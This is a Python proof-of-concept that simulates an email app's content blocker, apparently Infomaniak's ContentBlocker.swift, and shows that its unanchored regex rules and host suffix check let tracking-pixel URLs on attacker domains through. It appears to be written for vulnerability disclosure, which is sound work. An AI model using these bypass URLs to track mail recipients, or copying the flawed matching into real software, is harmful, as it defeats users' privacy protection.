import re
import json

# Simulated allowed hosts from ContentBlocker.swift
allowed_hosts = ["infomaniak.com", "infomaniak.ch", "infomaniak.statslive.info"]

def is_host_allowed_weak(host):
    # This is how ContentBlocker.swift implements it
    # return allowedHosts.contains { host.hasSuffix($0) }
    for allowed in allowed_hosts:
        if host.endswith(allowed):
            return True
    return False

def generate_content_rules(hosts):
    # This simulates ContentRuleGenerator and ContentBlocker logic
    rules = [
        {"action": {"type": "block"}, "trigger": {"url-filter": ".*"}}
    ]
    for host in hosts:
        rules.append({"action": {"type": "ignore-previous-rules"}, "trigger": {"url-filter": host}})
    return rules

def check_url_bypass(url, rules):
    # Simulates WKContentRuleList matching
    # Rules are processed in order.
    # ignore-previous-rules means if it matches, it's NOT blocked (if it was previously blocked)

    blocked = False
    match_rule = None

    for rule in rules:
        trigger = rule["trigger"]["url-filter"]
        # WKContentRuleList uses regular expressions for url-filter
        if re.search(trigger, url):
            if rule["action"]["type"] == "block":
                blocked = True
                match_rule = "BLOCK " + trigger
            elif rule["action"]["type"] == "ignore-previous-rules":
                blocked = False
                match_rule = "ALLOW " + trigger

    return blocked, match_rule

def document_has_remote_content_sim(src_list):
    # Simulates ContentBlocker.documentHasRemoteContent
    for src in src_list:
        # Simplified host extraction (ContentBlocker uses URL(string: src)?.host)
        # We simulate the vulnerability where an attacker can confuse the URL parser or use a fake suffix
        host_match = re.search(r'https?://([^/?#]+)', src)
        if host_match:
            host = host_match.group(1)
            if not is_host_allowed_weak(host):
                return True
    return False

# PoC Scenarios
malicious_urls = [
    # Bypass 1: Substring match in URL filter (Regex flaw)
    "https://attacker.com/tracker.png?q=infomaniak.com",
    # Bypass 2: Fake subdomain/suffix (isHostAllowed flaw)
    "https://evilinfomaniak.com/pixel.gif",
    # Bypass 3: Legitimate looking but attacker controlled
    "https://tracking.infomaniak.com.evil.com/tracker.png"
]

rules = generate_content_rules(allowed_hosts)

print("--- Remote Content Blocking Bypass PoC ---")
print(f"Allowed Hosts: {allowed_hosts}\n")

for url in malicious_urls:
    is_blocked, rule = check_url_bypass(url, rules)
    print(f"URL: {url}")
    print(f"  Matched Rule: {rule}")
    print(f"  Final Status (WebKit): {'BLOCKED' if is_blocked else 'ALLOWED (BYPASS!)'}")

    # Also check the banner detection
    has_remote = document_has_remote_content_sim([url])
    print(f"  Banner detection (detects remote content?): {'YES' if has_remote else 'NO (BYPASS!)'}")
    print("-" * 40)

# Demonstrate isHostAllowed flaw explicitly
print("\n--- Suffix Check Analysis (isHostAllowed) ---")
test_hosts = ["evilinfomaniak.com", "my-infomaniak.ch", "attacker.infomaniak.com"]
for h in test_hosts:
    print(f"Host: {h:25} -> Allowed: {is_host_allowed_weak(h)}")
